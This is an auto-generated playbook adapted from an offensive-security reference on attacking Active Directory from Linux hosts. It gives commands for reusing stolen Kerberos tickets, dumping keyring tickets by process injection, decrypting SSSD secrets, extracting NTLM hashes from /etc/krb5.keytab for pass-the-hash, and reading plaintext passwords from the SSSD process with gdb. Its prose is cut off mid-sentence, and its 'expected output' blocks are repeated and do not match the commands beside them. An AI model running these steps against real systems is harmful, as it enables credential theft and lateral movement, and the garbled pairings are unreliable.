# Active Directory - Linux

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F6600D209E457810`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/ad-adds-linux.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adds-linux.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

When tickets are set to be stored as a file on disk, the standard format and type is a CCACHE file. This is a simple binary file format to store Kerberos credentials. These files are typically stored in /tmp and scoped with 600 permissions List the current ticket used for authentication with env | grep KRB5CCNAME. The format is portable and the ticket can be reused by setting the environment variable with export KRB5CCNAME=/tmp/ticket.ccache. Kerberos ticket name format is krb5cc_%{uid} where uid is the user UID.

## Concept

When tickets are set to be stored as a file on disk, the standard format and type is a CCACHE file. This is a simple binary file format to store Kerberos credentials. These files are typically stored in /tmp and scoped with 600 permissions List the current ticket used for authentication with env | grep KRB5CCNAME. The format is portable and the ticket can be reused by setting the environment variable with export KRB5CCNAME=/tmp/ticket.ccache. Kerberos ticket name format is krb5cc_%{uid} where uid is the user UID.

## Objective

Reproduce the documented solution for Active Directory - Linux and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- CCACHE ticket reuse from /tmp
- CCACHE ticket reuse from keyring
- CCACHE ticket reuse from SSSD KCM
- CCACHE ticket reuse from keytab

## Tools

python, gdb, file, git

## Phases

### analysis: CCACHE ticket reuse from /tmp

When tickets are set to be stored as a file on disk, the standard format and type is a CCACHE file. This is a simple binary file format to store Kerberos credentials. These files are typically stored in /tmp and scoped with 600 permissions List the current ticket used for authentication with env | grep KRB5CCNAME. The format is portable and the ticket can be reused by setting the environment variable with export KRB5CCNAME=/tmp/ticket.ccache. Kerberos ticket name format is krb5cc_%{uid} where ui

```bash
ls /tmp/ | grep krb5cc
krb5cc_1000
krb5cc_1569901113
krb5cc_1569901115

export KRB5CCNAME=/tmp/krb5cc_1569901115
```

### analysis: CCACHE ticket reuse from keyring

Tool to extract Kerberos tickets from Linux kernel keys :

**Expected:** # Configuration and build
git clone https://github.com/TarlogicSecurity/tickey
cd tickey/tickey
make CONF=Release

[root@Lab-LSV01 /]# /tmp/tickey -i
[*] krb5 ccache_name = KEYRING:session:sess_%{uid}
[+] root detected, so... DUMP ALL THE TICKETS!!
[*] Trying to inject in tarlogic[1000] session...
[+] Successful injection at process 25723 of tarlogic[1000],look for tickets in /tmp/__krb_1000.ccache
[*] Trying to inject in velociraptor[1120601115] session...
[+] Successful injection at process 25794 of velociraptor[1120601115],look for tickets in /tmp/__krb_1120601115.ccache
[*] Trying to inject in trex[1120601113] session...
[+] Successful injection at process 25820 of trex[1120601113],look for tickets in /tmp/__krb_1120601113.ccache
[X] [uid:0] Error retrieving tickets

### analysis: CCACHE ticket reuse from SSSD KCM

System Security Services Daemon (SSSD) maintains a copy of the database at the path /var/lib/sss/secrets/secrets.ldb. The corresponding key is stored as a hidden file at the path /var/lib/sss/secrets/.secrets.mkey. By default, the key is only readable if you have root permissions. Invoking SSSDKCMExtractor with the --database and --key parameters will parse the database and decrypt the secrets. The credential cache Kerberos blob can be converted into a usable Kerberos CCache file that can be pas

```bash
git clone https://github.com/fireeye/SSSDKCMExtractor
python3 SSSDKCMExtractor.py --database secrets.ldb --key secrets.mkey
```

### analysis: CCACHE ticket reuse from keytab

Perform the documented CCACHE ticket reuse from keytab step.

```bash
git clone https://github.com/its-a-feature/KeytabParser
python KeytabParser.py /etc/krb5.keytab
klist -k /etc/krb5.keytab
```

### exfiltration: Extract accounts from /etc/krb5.keytab

The service keys used by services that run as root are usually stored in the keytab file /etc/krb5.keytab. This service key is the equivalent of the service's password, and must be kept secure. Use microsoft/klist to read the keytab file and parse its content. The key that you see when the key type is 23 is the actual NT Hash of the user. On Linux you can use sosdave/KeyTabExtract: we want RC4 HMAC hash to reuse the NLTM hash. On macOS you can use its-a-feature/bifrost. Connect to the machine us

```bash
python3 keytabextract.py krb5.keytab
[!] No RC4-HMAC located. Unable to extract NTLM hashes. # No luck
[+] Keytab File successfully imported.
        REALM : DOMAIN
        SERVICE PRINCIPAL : host/computer.domain
        NTLM HASH : 31d6cfe0d16ae931b73c59d7e0c089c0 # Lucky
```

**Expected:** $ klist.exe -t -K -e -k FILE:C:\Users\User\downloads\krb5.keytab
[...]
[26] Service principal: host/COMPUTER@DOMAIN
  KVNO: 25
  Key type: 23
  Key: 31d6cfe0d16ae931b73c59d7e0c089c0
  Time stamp: Oct 07,  2019 09:12:02
[...]

### exfiltration: Extract accounts from /etc/krb5.keytab (command 2)

The service keys used by services that run as root are usually stored in the keytab file /etc/krb5.keytab. This service key is the equivalent of the service's password, and must be kept secure. Use microsoft/klist to read the keytab file and parse its content. The key that you see when the key type is 23 is the actual NT Hash of the user. On Linux you can use sosdave/KeyTabExtract: we want RC4 HMAC hash to reuse the NLTM hash. On macOS you can use its-a-feature/bifrost. Connect to the machine us

```bash
./bifrost -action dump -source keytab -path test
```

**Expected:** $ klist.exe -t -K -e -k FILE:C:\Users\User\downloads\krb5.keytab
[...]
[26] Service principal: host/COMPUTER@DOMAIN
  KVNO: 25
  Key type: 23
  Key: 31d6cfe0d16ae931b73c59d7e0c089c0
  Time stamp: Oct 07,  2019 09:12:02
[...]

### exfiltration: Extract accounts from /etc/krb5.keytab (command 3)

The service keys used by services that run as root are usually stored in the keytab file /etc/krb5.keytab. This service key is the equivalent of the service's password, and must be kept secure. Use microsoft/klist to read the keytab file and parse its content. The key that you see when the key type is 23 is the actual NT Hash of the user. On Linux you can use sosdave/KeyTabExtract: we want RC4 HMAC hash to reuse the NLTM hash. On macOS you can use its-a-feature/bifrost. Connect to the machine us

```bash
netexec 10.XXX.XXX.XXX -u 'COMPUTER$' -H "31d6cfe0d16ae931b73c59d7e0c089c0" -d "DOMAIN"
10.XXX.XXX.XXX:445 HOSTNAME-01   [+] DOMAIN\COMPUTER$ 31d6cfe0d16ae931b73c59d7e0c089c0
```

**Expected:** $ klist.exe -t -K -e -k FILE:C:\Users\User\downloads\krb5.keytab
[...]
[26] Service principal: host/COMPUTER@DOMAIN
  KVNO: 25
  Key type: 23
  Key: 31d6cfe0d16ae931b73c59d7e0c089c0
  Time stamp: Oct 07,  2019 09:12:02
[...]

### exfiltration: Extract accounts from /etc/sssd/sssd.conf

sss_obfuscate converts a given password into human-unreadable format and places it into appropriate domain section of the SSSD config file, usually located at /etc/sssd/sssd.conf The obfuscated password is put into "ldap_default_authtok" parameter of a given SSSD domain and the "ldap_default_authtok_type" parameter is set to "obfuscated_password". De-obfuscate the content of the ldap_default_authtok variable with mludvig/sss_deobfuscate

```bash
./sss_deobfuscate [ldap_default_authtok_base64_encoded]
./sss_deobfuscate AAAQABagVAjf9KgUyIxTw3A+HUfbig7N1+L0qtY4xAULt2GYHFc1B3CBWGAE9ArooklBkpxQtROiyCGDQH+VzLHYmiIAAQID
```

**Expected:** [sssd]
config_file_version = 2
...
[domain/LDAP]
...
ldap_uri = ldap://127.0.0.1
ldap_search_base = ou=People,dc=srv,dc=world
ldap_default_authtok_type = obfuscated_password
ldap_default_authtok = [BASE64_ENCODED_TOKEN]

### exfiltration: Extract accounts from SSSD keyring

Requirements: krb5_store_password_if_offline = True in /etc/sssd/sssd.conf Exploit: When krb5_store_password_if_offline is enabled, the AD password is stored plaintext. Grab the PID of the SSSD process and hook it in gdb. Then list the process keyrings. From the /tmp/output locate the key_id for the user you want. Back to GDB:

```bash
gdb -p 
call system("keyctl show > /tmp/output")
```

**Expected:** [domain/domain.local]
cache_credentials = True
ipa_domain = domain.local
id_provider = ipa
auth_provider = ipa
access_provider = ipa
chpass_provider = ipa
ipa_server = _srv_, server.domain.local
krb5_store_password_if_offline = true

### exfiltration: Extract accounts from SSSD keyring (command 2)

Requirements: krb5_store_password_if_offline = True in /etc/sssd/sssd.conf Exploit: When krb5_store_password_if_offline is enabled, the AD password is stored plaintext. Grab the PID of the SSSD process and hook it in gdb. Then list the process keyrings. From the /tmp/output locate the key_id for the user you want. Back to GDB:

```bash
Session Keyring
 237034099 --alswrv      0     0  keyring: _ses
 689325199 --alswrv      0     0   \_ user: user@domain.local
```

**Expected:** [domain/domain.local]
cache_credentials = True
ipa_domain = domain.local
id_provider = ipa
auth_provider = ipa
access_provider = ipa
chpass_provider = ipa
ipa_server = _srv_, server.domain.local
krb5_store_password_if_offline = true

### exfiltration: Extract accounts from SSSD keyring (command 3)

Requirements: krb5_store_password_if_offline = True in /etc/sssd/sssd.conf Exploit: When krb5_store_password_if_offline is enabled, the AD password is stored plaintext. Grab the PID of the SSSD process and hook it in gdb. Then list the process keyrings. From the /tmp/output locate the key_id for the user you want. Back to GDB:

```bash
call system("keyctl print 689325199 > /tmp/output")
```

**Expected:** [domain/domain.local]
cache_credentials = True
ipa_domain = domain.local
id_provider = ipa
auth_provider = ipa
access_provider = ipa
chpass_provider = ipa
ipa_server = _srv_, server.domain.local
krb5_store_password_if_offline = true

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/ad-adds-linux.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adds-linux.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
